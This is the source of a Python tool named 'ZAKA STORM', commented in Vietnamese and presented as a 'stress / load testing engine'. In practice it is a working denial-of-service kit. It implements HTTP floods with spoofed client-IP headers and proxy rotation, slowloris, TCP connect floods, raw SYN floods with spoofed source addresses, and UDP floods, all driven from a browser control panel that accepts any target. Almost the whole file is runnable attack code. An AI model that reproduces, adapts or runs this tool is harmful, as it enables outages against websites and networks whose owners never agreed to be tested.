#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ZAKA STORM v2.0  —  multi-vector stress / load testing engine  (1 file duy nhat)
================================================================================
Chay KHONG tham so  ->  tu mo web panel + tu bat trinh duyet:
    python3 zaka-storm.py
    python3 zaka-storm.py --port 9000
    python3 zaka-storm.py --host 0.0.0.0 --port 8080     # cho may khac / dien thoai vao

Chay CLI truc tiep (khong qua web):
    python3 zaka-storm.py -u https://target.com -v multi -c 800 -d 120
    python3 zaka-storm.py -u https://target.com -v http -c 2000 --proxies proxies.txt
    sudo python3 zaka-storm.py -u 1.2.3.4 -p 443 -v syn -c 4

Vectors:
  http  : async HTTP/HTTPS flood (GET/POST/HEAD/random), cache-bust path,
          spoof X-Forwarded-For, keep-alive, rotate proxy
  slow  : slowloris (giu ket noi, ban header tung manh)
  conn  : TCP connect flood (lam day backlog listen queue)
  syn   : raw TCP SYN flood (spoof source IP, can root)
  udp   : UDP flood (payload ngau nhien, port ngau nhien)
  multi : chay song song nhieu vector cung luc  <-- manh nhat

Chi can Python 3.8+ (rieng vector http can: pip install aiohttp).
"""

import argparse
import asyncio
import json
import os
import random
import re
import signal
import socket
import struct
import subprocess
import sys
import threading
import time
import webbrowser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, urlencode

SELF = os.path.abspath(__file__)
HERE = os.path.dirname(SELF)

try:
    import aiohttp
except ImportError:
    aiohttp = None


# ============================================================================
#  PHAN 1 : ENGINE
# ============================================================================

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
]
LANGS = ["vi-VN,vi;q=0.9,en;q=0.8", "en-US,en;q=0.9", "ja-JP,ja;q=0.9",
         "zh-CN,zh;q=0.9", "ko-KR,ko;q=0.9", "fr-FR,fr;q=0.8", "ru-RU,ru;q=0.8"]
REFERS = ["https://www.google.com/", "https://www.facebook.com/", "https://t.co/",
          "https://www.bing.com/", "https://duckduckgo.com/", "https://zalo.me/"]
ACCEPT = ["text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
          "application/json, text/plain, */*",
          "text/html,application/xhtml+xml,*/*;q=0.8",
          "image/webp,image/apng,*/*;q=0.8"]
METHODS = ["GET", "GET", "GET", "POST", "HEAD", "PUT", "OPTIONS", "DELETE"]
PATHS = ["/", "/index", "/home", "/login", "/api/v1/", "/search", "/product",
         "/?id=", "/static/js/app.js", "/san-pham/", "/tin-tuc/", "/gio-hang/"]


def rnd_ip():
    """IP ngau nhien de spoof header / source."""
    while True:
        a = random.randint(1, 254)
        if a in (10, 127, 0):
            continue
        b, c, d = (random.randint(0, 255) for _ in range(3))
        if (a, b) in ((192, 168), (172, 16), (169, 254)):
            continue
        return f"{a}.{b}.{c}.{d}"


def rnd_path():
    p = random.choice(PATHS)
    p += "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789")
                 for _ in range(random.randint(6, 14)))
    return p + "?" + urlencode({str(random.randint(1, 99999)): str(random.getrandbits(32))})


def rnd_headers(host):
    return {
        "Host": host,
        "User-Agent": random.choice(UAS),
        "Accept": random.choice(ACCEPT),
        "Accept-Language": random.choice(LANGS),
        "Accept-Encoding": "gzip, deflate, br",
        "Referer": random.choice(REFERS) + rnd_path(),
        "Connection": random.choice(["keep-alive", "keep-alive", "keep-alive", "close"]),
        "Cache-Control": random.choice(["no-cache", "no-store", "max-age=0"]),
        "Pragma": "no-cache",
        "X-Forwarded-For": rnd_ip(),
        "X-Real-IP": rnd_ip(),
        "X-Forwarded-Host": host,
        "X-Originating-IP": rnd_ip(),
        "CF-Connecting-IP": rnd_ip(),
        "True-Client-IP": rnd_ip(),
        "Client-IP": rnd_ip(),
        "Forwarded": f"for={rnd_ip()};proto=https",
        "Origin": f"https://{host}",
        "DNT": random.choice(["1", "0"]),
        "Upgrade-Insecure-Requests": "1",
    }


# ----------------------------------------------------------------------------
# Thong ke
# ----------------------------------------------------------------------------
class Stats:
    def __init__(self):
        self.req = 0
        self.err = 0
        self.bytes = 0
        self.packets = 0
        self.t0 = time.time()
        self._last_req = 0
        self._last_bytes = 0
        self._last_t = self.t0

    def tick(self, label):
        now = time.time()
        dt = max(now - self._last_t, 1e-6)
        rps = (self.req - self._last_req) / dt
        bps = (self.bytes - self._last_bytes) / dt
        self._last_req, self._last_bytes, self._last_t = self.req, self.bytes, now
        el = now - self.t0
        print(f"\r[{el:6.1f}s] {label}  req={self.req:>10,}  "
              f"rps={rps:>9,.0f}  err={self.err:>8,}  "
              f"nx={bps / 1048576:>7.2f} MB/s  pkt={self.packets:>9,}",
              end="", flush=True)


STOP = False
cfg_hold = 60


# ----------------------------------------------------------------------------
# 1. HTTP FLOOD
# ----------------------------------------------------------------------------
async def http_worker(worker_id, url, cfg, stats, proxies):
    host = url.hostname
    port = url.port or (443 if url.scheme == "https" else 80)
    base = f"{url.scheme}://{host}" + (f":{port}" if url.port else "")
    proxy = random.choice(proxies) if proxies else None

    conn = aiohttp.TCPConnector(limit=0, ttl_dns_cache=300, ssl=False,
                                enable_cleanup_closed=True, force_close=False)
    timeout = aiohttp.ClientTimeout(total=cfg.timeout, connect=cfg.timeout)
    jar = aiohttp.DummyCookieJar()

    async with aiohttp.ClientSession(connector=conn, timeout=timeout,
                                     cookie_jar=jar, auto_decompress=False) as s:
        while not STOP:
            try:
                m = random.choice(METHODS)
                h = rnd_headers(host)
                kwargs = {"headers": h, "proxy": proxy,
                          "allow_redirects": False, "compress": False}
                if m in ("POST", "PUT"):
                    kwargs["data"] = os.urandom(random.randint(64, 2048))
                async with s.request(m, base + rnd_path(), **kwargs) as r:
                    body = await r.read()
                    stats.bytes += len(body)
                    stats.req += 1
            except Exception:
                stats.err += 1
                stats.req += 1
                if stats.err % 200 == 0:
                    await asyncio.sleep(0.05)


# ----------------------------------------------------------------------------
# 2. SLOWLORIS
# ----------------------------------------------------------------------------
async def slow_worker(host, port, use_ssl, stats):
    while not STOP:
        try:
            r, w = await asyncio.open_connection(host, port, ssl=None, limit=1 << 16)
            req = (f"GET {rnd_path()} HTTP/1.1\r\nHost: {host}\r\n"
                   f"User-Agent: {random.choice(UAS)}\r\n"
                   f"X-Forwarded-For: {rnd_ip()}\r\n"
                   "Accept: */*\r\nConnection: keep-alive\r\n")
            w.write(req.encode())
            await w.drain()
            stats.req += 1
            # ban header tung manh, giu socket mo cang lau cang tot
            for _ in range(cfg_hold):
                if STOP:
                    break
                w.write(f"X-Pad-{random.randint(1, 9999)}: {random.getrandbits(64):x}\r\n".encode())
                await w.drain()
                await asyncio.sleep(random.uniform(4.5, 9.0))
            w.close()
        except Exception:
            stats.err += 1
            stats.req += 1
            await asyncio.sleep(0.01)


# ----------------------------------------------------------------------------
# 3. TCP CONNECT FLOOD
# ----------------------------------------------------------------------------
async def conn_worker(host, port, stats):
    while not STOP:
        try:
            fut = asyncio.open_connection(host, port)
            r, w = await asyncio.wait_for(fut, timeout=3)
            w.write(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
            await w.drain()
            stats.req += 1
            # khong dong ngay -> giu slot
            await asyncio.sleep(random.uniform(0.2, 1.5))
            w.close()
        except Exception:
            stats.err += 1
            stats.req += 1


# ----------------------------------------------------------------------------
# 4. RAW SYN  (can root)
# ----------------------------------------------------------------------------
def _cksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF


def build_syn(src_ip, dst_ip, src_port, dst_port, seq):
    ip_ihl = 5
    ip_ver = 4
    ip_tos = 0
    ip_tot_len = 40
    ip_id = random.randint(1, 65535)
    ip_frag = 0
    ip_ttl = random.randint(64, 255)
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0
    ip_saddr = socket.inet_aton(src_ip)
    ip_daddr = socket.inet_aton(dst_ip)

    ip_ihl_ver = (ip_ver << 4) + ip_ihl
    ip_header = struct.pack("!BBHHHBBH4s4s", ip_ihl_ver, ip_tos, ip_tot_len,
                            ip_id, ip_frag, ip_ttl, ip_proto, ip_check,
                            ip_saddr, ip_daddr)
    tcp_offset_res = (5 << 4) + 0
    tcp_flags = 0x02  # SYN
    tcp_header = struct.pack("!HHLLBBHHH", src_port, dst_port, seq, 0,
                             tcp_offset_res, tcp_flags, 65535, 0, 0)
    psh = ip_saddr + ip_daddr + struct.pack("!BBH", 0, ip_proto, len(tcp_header))
    tcp_check = _cksum(tcp_header + psh)
    tcp_header = struct.pack("!HHLLBBHHH", src_port, dst_port, seq, 0,
                             tcp_offset_res, tcp_flags, 65535, tcp_check, 0)
    return (ip_header, tcp_header,
            struct.pack("!4s4sBBH", ip_saddr, ip_daddr, 0, ip_proto, len(tcp_header)) + tcp_header)


def syn_flood(dst_ip, dst_port, stats):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    except PermissionError:
        print("\n[!] SYN flood can quyen root: sudo python3 ...")
        return
    while not STOP:
        try:
            src = rnd_ip()
            sp = random.randint(1024, 65535)
            _, _, pkt = build_syn(src, dst_ip, sp, dst_port, random.getrandbits(32))
            s.sendto(pkt, (dst_ip, dst_port))
            stats.packets += 1
            stats.req += 1
        except Exception:
            stats.err += 1


# ----------------------------------------------------------------------------
# 5. UDP FLOOD
# ----------------------------------------------------------------------------
def udp_flood(dst_ip, dst_port, stats, spoof=False):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
    except Exception:
        pass
    while not STOP:
        try:
            port = dst_port if random.random() < 0.7 else random.randint(1, 65535)
            size = random.choice([512, 1024, 1200, 1400, 1472, 2048, 4096])
            sock.sendto(os.urandom(size), (dst_ip, port))
            stats.packets += 1
            stats.req += 1
            stats.bytes += size
        except Exception:
            stats.err += 1


# ----------------------------------------------------------------------------
# Engine runner
# ----------------------------------------------------------------------------
def load_proxies(path):
    if not path or not os.path.exists(path):
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if "://" not in line:
                line = "http://" + line
            out.append(line)
    return out


async def reporter(stats, label):
    while not STOP:
        await asyncio.sleep(1)
        stats.tick(label)


async def run(cfg):
    global STOP, cfg_hold
    STOP = False
    cfg_hold = cfg.hold
    stats = Stats()
    proxies = load_proxies(cfg.proxies)

    if "http" in cfg.vector and aiohttp is None:
        print("[!] Vector http can aiohttp -> pip install aiohttp")
        return

    parsed = urlparse(cfg.url if "://" in cfg.url else "http://" + cfg.url)
    host = parsed.hostname
    port = cfg.port or parsed.port or (443 if parsed.scheme == "https" else 80)
    ip = None
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        print(f"[!] Khong resolve duoc {host}")

    print(f"""
  ╔══════════════════════════════════════════════════╗
  ║   ZAKA STORM v2.0   multi-vector stress engine   ║
  ╚══════════════════════════════════════════════════╝
   target   : {host}  ->  {ip}:{port}
   vectors  : {', '.join(cfg.vector)}
   threads  : {cfg.concurrency}
   duration : {cfg.duration}s
   proxies  : {len(proxies)}
""")

    tasks = [asyncio.create_task(reporter(stats, "+".join(cfg.vector)))]

    for v in cfg.vector:
        if v == "http":
            n = cfg.concurrency
            tasks += [asyncio.create_task(http_worker(i, parsed, cfg, stats, proxies))
                      for i in range(n)]
        elif v == "slow":
            n = max(50, cfg.concurrency // 4)
            tasks += [asyncio.create_task(slow_worker(host, port, parsed.scheme == "https", stats))
                      for _ in range(n)]
        elif v == "conn":
            n = max(50, cfg.concurrency // 2)
            tasks += [asyncio.create_task(conn_worker(host, port, stats)) for _ in range(n)]
        elif v == "udp":
            n = max(2, cfg.concurrency // 200)
            for _ in range(n):
                tasks.append(asyncio.create_task(
                    asyncio.to_thread(udp_flood, ip or host, port, stats)))
        elif v == "syn":
            n = max(1, cfg.concurrency // 400)
            for _ in range(n):
                tasks.append(asyncio.create_task(
                    asyncio.to_thread(syn_flood, ip or host, port, stats)))

    await asyncio.sleep(cfg.duration)
    STOP = True
    for t in tasks:
        t.cancel()
    await asyncio.sleep(0.4)

    el = max(time.time() - stats.t0, 1e-6)
    print(f"""

  ── KET QUA ───────────────────────────────────────
   thoi gian     : {el:.1f}s
   tong request  : {stats.req:,}
   tb / giay     : {stats.req / el:,.0f} req/s
   loi           : {stats.err:,}
   du lieu       : {stats.bytes / 1048576:.2f} MB
   goi tin (L4)  : {stats.packets:,}
  ──────────────────────────────────────────────────
""")


def engine_main():
    ap = argparse.ArgumentParser(description="ZAKA STORM - multi-vector stress tester")
    ap.add_argument("-u", "--url", required=True, help="target: https://host  hoac  1.2.3.4")
    ap.add_argument("-p", "--port", type=int, default=0, help="port dich (khi dung IP)")
    ap.add_argument("-v", "--vector", default="multi",
                    help="http | slow | conn | syn | udp | multi  (nhieu vector: http,syn)")
    ap.add_argument("-c", "--concurrency", type=int, default=500, help="so worker")
    ap.add_argument("-d", "--duration", type=int, default=60, help="giay chay")
    ap.add_argument("--timeout", type=float, default=8.0)
    ap.add_argument("--hold", type=int, default=60, help="slowloris: so vong giu socket")
    ap.add_argument("--proxies", default=None, help="file proxy, moi dong 1 proxy")
    cfg = ap.parse_args()

    if cfg.vector == "multi":
        cfg.vector = ["http", "slow", "conn"]
    else:
        cfg.vector = [x.strip() for x in cfg.vector.split(",") if x.strip()]

    try:
        asyncio.run(run(cfg))
    except KeyboardInterrupt:
        print("\n[!] dung boi nguoi dung")


# ============================================================================
#  PHAN 2 : WEB PANEL
# ============================================================================

LOCK = threading.Lock()
STATE = {
    "running": False,
    "target": "",
    "vectors": "",
    "workers": 0,
    "duration": 0,
    "t0": 0.0,
    "elapsed": 0.0,
    "req": 0,
    "rps": 0,
    "err": 0,
    "mbps": 0.0,
    "pkt": 0,
    "exit": None,
    "log": [],
}
PROC = None
READER = None

STAT_RE = re.compile(
    r"\[(\s*[\d.]+)s\]\s+(\S+)\s+req=\s*([\d,]+)\s+rps=\s*([\d,]+)\s+err=\s*([\d,]+)"
    r"\s+nx=\s*([\d.]+)\s*MB/s\s+pkt=\s*([\d,]+)"
)
ANSI_RE = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")


def _num(s):
    try:
        return int(s.replace(",", ""))
    except Exception:
        return 0


def add_log(line):
    line = ANSI_RE.sub("", line).rstrip()
    if not line.strip():
        return
    with LOCK:
        STATE["log"].append(line)
        if len(STATE["log"]) > 400:
            del STATE["log"][:-400]


def reader_thread(proc):
    """Doc stdout cua engine, tach theo \\r va \\n, cap nhat STATE."""
    buf = ""
    stream = proc.stdout
    while True:
        chunk = stream.read(1)
        if not chunk:
            break
        if chunk in ("\r", "\n"):
            line = buf
            buf = ""
            if not line.strip():
                continue
            m = STAT_RE.search(line)
            if m:
                with LOCK:
                    STATE["elapsed"] = float(m.group(1))
                    STATE["vectors"] = m.group(2)
                    STATE["req"] = _num(m.group(3))
                    STATE["rps"] = _num(m.group(4))
                    STATE["err"] = _num(m.group(5))
                    STATE["mbps"] = float(m.group(6))
                    STATE["pkt"] = _num(m.group(7))
            else:
                add_log(line)
        else:
            buf += chunk
            if len(buf) > 4000:
                add_log(buf)
                buf = ""
    if buf.strip():
        add_log(buf)
    code = proc.wait()
    with LOCK:
        STATE["running"] = False
        STATE["exit"] = code
    add_log(f"[x] tien trinh ket thuc (code {code})")


def build_cmd(p):
    vector = str(p.get("vector") or "multi").strip()
    url = str(p.get("target") or "").strip()
    workers = max(1, int(p.get("workers") or 500))
    duration = max(1, int(p.get("duration") or 60))
    timeout = float(p.get("timeout") or 8.0)
    hold = int(p.get("hold") or 60)
    cmd = [sys.executable, "-u", SELF, "-u", url, "-v", vector,
           "-c", str(workers), "-d", str(duration),
           "--timeout", str(timeout), "--hold", str(hold)]
    port = int(p.get("port") or 0)
    if port:
        cmd += ["-p", str(port)]
    proxies = str(p.get("proxies") or "").strip()
    if proxies:
        ppath = os.path.join(HERE, "proxies.txt")
        with open(ppath, "w", encoding="utf-8") as f:
            f.write(proxies + "\n")
        cmd += ["--proxies", ppath]
    return cmd


def start(p):
    global PROC, READER
    with LOCK:
        if STATE["running"]:
            return False, "Dang chay roi, bam STOP truoc."
    url = str(p.get("target") or "").strip()
    if not url:
        return False, "Thieu target."
    cmd = build_cmd(p)
    with LOCK:
        STATE.update({
            "running": True, "target": url,
            "vectors": str(p.get("vector") or "multi"),
            "workers": int(p.get("workers") or 500),
            "duration": int(p.get("duration") or 60),
            "t0": time.time(), "elapsed": 0.0,
            "req": 0, "rps": 0, "err": 0, "mbps": 0.0, "pkt": 0,
            "exit": None, "log": [],
        })
    try:
        PROC = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, bufsize=0,
                                universal_newlines=True, encoding="utf-8",
                                errors="replace")
    except Exception as e:
        with LOCK:
            STATE["running"] = False
        return False, str(e)
    READER = threading.Thread(target=reader_thread, args=(PROC,), daemon=True)
    READER.start()
    add_log("[>] bat dau: " + " ".join(cmd[2:]))
    return True, "ok"


def stop():
    global PROC
    if PROC is None or PROC.poll() is not None:
        with LOCK:
            STATE["running"] = False
        return True, "Khong co tien trinh nao dang chay."
    try:
        PROC.send_signal(signal.SIGINT)
        try:
            PROC.wait(timeout=3)
        except subprocess.TimeoutExpired:
            PROC.terminate()
            try:
                PROC.wait(timeout=3)
            except subprocess.TimeoutExpired:
                PROC.kill()
    except Exception as e:
        return False, str(e)
    add_log("[!] da dung")
    return True, "stopped"


def status():
    with LOCK:
        st = dict(STATE)
        st["log"] = STATE["log"][-120:]
        if st["running"] and PROC is not None and PROC.poll() is not None:
            st["running"] = False
        if st["running"]:
            st["elapsed"] = max(st["elapsed"], time.time() - st["t0"])
        return st


# ---------------------------------------------------------------------------
# HTML
# ---------------------------------------------------------------------------
PAGE = r"""<!DOCTYPE html>
<html lang="vi"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ZAKA STORM — Control Panel</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{--bg:#0b0e14;--card:#141924;--line:#232a38;--txt:#e6edf7;--dim:#7d8799;
--acc:#36e0a5;--acc2:#4d9bff;--red:#ff5f6d;--amber:#ffb020}
body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,"Helvetica Neue",Arial,sans-serif;
background:radial-gradient(1200px 600px at 15% -10%,#16233a 0%,transparent 60%),
radial-gradient(900px 500px at 100% 0%,#1b2b26 0%,transparent 55%),var(--bg);
color:var(--txt);min-height:100vh;padding:18px}
.wrap{max-width:1080px;margin:0 auto}
header{display:flex;align-items:center;gap:14px;margin-bottom:18px;flex-wrap:wrap}
.logo{width:44px;height:44px;border-radius:12px;display:grid;place-items:center;font-size:22px;
background:linear-gradient(135deg,#36e0a5,#4d9bff);color:#08120e;font-weight:800}
h1{font-size:19px;letter-spacing:.4px}
h1 span{color:var(--dim);font-size:12px;display:block;font-weight:400;letter-spacing:0}
.dot{width:9px;height:9px;border-radius:50%;background:#4a5364;margin-left:auto}
.dot.on{background:var(--acc);box-shadow:0 0 12px var(--acc)}
.badge{font-size:12px;color:var(--dim);border:1px solid var(--line);padding:5px 10px;border-radius:999px}
.grid{display:grid;grid-template-columns:340px 1fr;gap:14px}
@media(max-width:820px){.grid{grid-template-columns:1fr}}
.card{background:linear-gradient(180deg,#151b27,#111621);border:1px solid var(--line);
border-radius:16px;padding:16px}
label{display:block;font-size:11.5px;text-transform:uppercase;letter-spacing:.8px;color:var(--dim);margin:12px 0 6px}
label:first-of-type{margin-top:0}
input,select,textarea{width:100%;background:#0d1220;border:1px solid var(--line);color:var(--txt);
border-radius:10px;padding:10px 12px;font-size:14px;outline:none;font-family:inherit}
input:focus,select:focus,textarea:focus{border-color:var(--acc2);box-shadow:0 0 0 3px rgba(77,155,255,.12)}
textarea{resize:vertical;min-height:74px;font-family:ui-monospace,Menlo,Consolas,monospace;font-size:12px}
.row{display:grid;grid-template-columns:1fr 1fr;gap:10px}
.btns{display:flex;gap:10px;margin-top:16px}
button{flex:1;border:0;border-radius:11px;padding:12px;font-size:14px;font-weight:700;
cursor:pointer;transition:.15s;font-family:inherit}
.go{background:linear-gradient(135deg,#36e0a5,#2bb98a);color:#07130e}
.go:hover{filter:brightness(1.08)}
.stop{background:#2a1b21;color:var(--red);border:1px solid #43222b;flex:0 0 110px}
.stop:hover{background:#3a222a}
button:disabled{opacity:.4;cursor:not-allowed}
.stats{display:grid;grid-template-columns:repeat(3,1fr);gap:10px}
@media(max-width:560px){.stats{grid-template-columns:repeat(2,1fr)}}
.st{background:#0e1420;border:1px solid var(--line);border-radius:13px;padding:12px}
.st b{display:block;font-size:21px;font-variant-numeric:tabular-nums;letter-spacing:-.5px}
.st small{color:var(--dim);font-size:11px;text-transform:uppercase;letter-spacing:.7px}
.st.g b{color:var(--acc)} .st.b b{color:var(--acc2)} .st.r b{color:var(--red)}
.st.a b{color:var(--amber)}
.meta{margin:14px 0 10px;font-size:12.5px;color:var(--dim);display:flex;gap:14px;flex-wrap:wrap}
.meta b{color:var(--txt);font-weight:600}
pre{background:#080c14;border:1px solid var(--line);border-radius:13px;padding:13px;
height:290px;overflow:auto;font-family:ui-monospace,Menlo,Consolas,monospace;
font-size:11.5px;line-height:1.65;white-space:pre-wrap;word-break:break-word}
pre .ok{color:var(--acc)} pre .bad{color:var(--red)} pre .dim{color:var(--dim)}
.bar{height:4px;background:#0d1220;border-radius:99px;overflow:hidden;margin-top:14px}
.bar i{display:block;height:100%;width:0;background:linear-gradient(90deg,#36e0a5,#4d9bff);transition:width .4s}
.tip{font-size:11.5px;color:var(--dim);margin-top:10px;line-height:1.6}
</style></head><body><div class="wrap">
<header>
  <div class="logo">Z</div>
  <h1>ZAKA STORM<span>multi-vector control panel</span></h1>
  <div class="badge" id="chip">idle</div>
  <div class="dot" id="dot"></div>
</header>

<div class="grid">
  <div class="card">
    <label>Target (URL hoac IP)</label>
    <input id="target" placeholder="https://target.com" value="">
    <label>Vector</label>
    <select id="vector">
      <option value="multi">multi — HTTP + slow + conn</option>
      <option value="http">http — Layer 7 flood</option>
      <option value="slow">slow — slowloris</option>
      <option value="conn">conn — TCP connect</option>
      <option value="syn">syn — SYN flood (root)</option>
      <option value="udp">udp — UDP flood</option>
      <option value="http,syn,udp">http + syn + udp (nang)</option>
    </select>
    <div class="row">
      <div><label>Workers</label><input id="workers" type="number" value="1000" min="1"></div>
      <div><label>Giay</label><input id="duration" type="number" value="120" min="1"></div>
    </div>
    <div class="row">
      <div><label>Timeout</label><input id="timeout" type="number" value="8" step="0.5"></div>
      <div><label>Hold (slow)</label><input id="hold" type="number" value="60"></div>
    </div>
    <label>Proxy (moi dong 1 cai, de trong neu khong dung)</label>
    <textarea id="proxies" placeholder="host:port&#10;http://user:pass@host:port"></textarea>
    <div class="btns">
      <button class="go" id="btnGo">START</button>
      <button class="stop" id="btnStop" disabled>STOP</button>
    </div>
    <div class="tip" id="hint">San sang.</div>
  </div>

  <div class="card">
    <div class="stats">
      <div class="st b"><small>Request</small><b id="sReq">0</b></div>
      <div class="st g"><small>Req / giay</small><b id="sRps">0</b></div>
      <div class="st a"><small>Thoi gian</small><b id="sSec">0s</b></div>
      <div class="st r"><small>Loi</small><b id="sErr">0</b></div>
      <div class="st b"><small>Bang thong</small><b id="sMb">0.00</b></div>
      <div class="st g"><small>Packet L4</small><b id="sPkt">0</b></div>
    </div>
    <div class="meta">
      <div>target: <b id="mTarget">—</b></div>
      <div>vector: <b id="mVec">—</b></div>
      <div>workers: <b id="mWork">—</b></div>
    </div>
    <div class="bar"><i id="prog"></i></div>
    <pre id="log"><span class="dim">// log se hien o day</span></pre>
  </div>
</div>
</div>
<script>
const $=id=>document.getElementById(id);
let timer=null;
function fmt(n){return (n||0).toLocaleString('en-US')}
function paint(s){
  $('sReq').textContent=fmt(s.req);
  $('sRps').textContent=fmt(s.rps);
  $('sSec').textContent=(s.elapsed||0).toFixed(0)+'s';
  $('sErr').textContent=fmt(s.err);
  $('sMb').textContent=(s.mbps||0).toFixed(2);
  $('sPkt').textContent=fmt(s.pkt);
  $('mTarget').textContent=s.target||'—';
  $('mVec').textContent=s.vectors||'—';
  $('mWork').textContent=s.workers||'—';
  const p=s.duration?Math.min(100,(s.elapsed/s.duration)*100):0;
  $('prog').style.width=p+'%';
  $('dot').className='dot'+(s.running?' on':'');
  $('chip').textContent=s.running?'running':'idle';
  $('btnGo').disabled=s.running;
  $('btnStop').disabled=!s.running;
  if(s.log&&s.log.length){
    const box=$('log');
    const stick=box.scrollTop+box.clientHeight>=box.scrollHeight-40;
    box.innerHTML=s.log.map(l=>{
      let c=l.startsWith('[x]')||l.startsWith('[!]')?'bad':(l.startsWith('[>]')?'ok':'dim');
      return '<span class="'+c+'">'+l.replace(/[<>&]/g,m=>({'<':'&lt;','>':'&gt;','&':'&amp;'}[m]))+'</span>';
    }).join('\n');
    if(stick)box.scrollTop=box.scrollHeight;
  }
}
async function tick(){
  try{const r=await fetch('/api/status');const s=await r.json();paint(s);}catch(e){}
}
function loop(){clearInterval(timer);timer=setInterval(tick,1000);}
$('btnGo').onclick=async()=>{
  const body={target:$('target').value.trim(),vector:$('vector').value,
    workers:+$('workers').value,duration:+$('duration').value,
    timeout:+$('timeout').value,hold:+$('hold').value,proxies:$('proxies').value};
  if(!body.target){$('hint').textContent='Nhap target da.';return;}
  $('hint').textContent='...';
  const r=await fetch('/api/start',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify(body)});
  const j=await r.json();
  $('hint').textContent=j.ok?'Dang chay.':'Loi: '+j.msg;
  tick();
};
$('btnStop').onclick=async()=>{
  await fetch('/api/stop',{method:'POST'});
  $('hint').textContent='Da dung.';
  tick();
};
$('target').value=localStorage.getItem('st_target')||'';
$('vector').value=localStorage.getItem('st_vec')||'multi';
$('workers').value=localStorage.getItem('st_work')||1000;
$('duration').value=localStorage.getItem('st_dur')||120;
['target','vector','workers','duration'].forEach(id=>$(id).addEventListener('change',()=>{
  localStorage.setItem('st_'+{target:'target',vector:'vec',workers:'work',duration:'dur'}[id],$(id).value);
}));
tick();loop();
</script></body></html>
"""


class H(BaseHTTPRequestHandler):
    server_version = "ZakaStormWeb/2.0"

    def log_message(self, *a):
        pass

    def _send(self, code, body, ctype="application/json; charset=utf-8"):
        if isinstance(body, (dict, list)):
            body = json.dumps(body, ensure_ascii=False)
        raw = body.encode("utf-8") if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(raw)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        try:
            self.wfile.write(raw)
        except Exception:
            pass

    def do_GET(self):
        p = urlparse(self.path).path
        if p in ("/", "/index.html"):
            self._send(200, PAGE, "text/html; charset=utf-8")
        elif p == "/api/status":
            self._send(200, status())
        elif p == "/favicon.ico":
            self._send(204, b"")
        else:
            self._send(404, {"ok": False, "msg": "not found"})

    def do_POST(self):
        p = urlparse(self.path).path
        n = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(n) if n else b"{}"
        try:
            data = json.loads(raw or b"{}")
        except Exception:
            data = {}
        if p == "/api/start":
            ok, msg = start(data)
            self._send(200, {"ok": ok, "msg": msg})
        elif p == "/api/stop":
            ok, msg = stop()
            self._send(200, {"ok": ok, "msg": msg})
        else:
            self._send(404, {"ok": False, "msg": "not found"})


def _lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return None


def _serve(host, port):
    """Bind server, tra ve (srv, port) hoac nem loi."""
    srv = ThreadingHTTPServer((host, port), H)
    srv.daemon_threads = True
    return srv


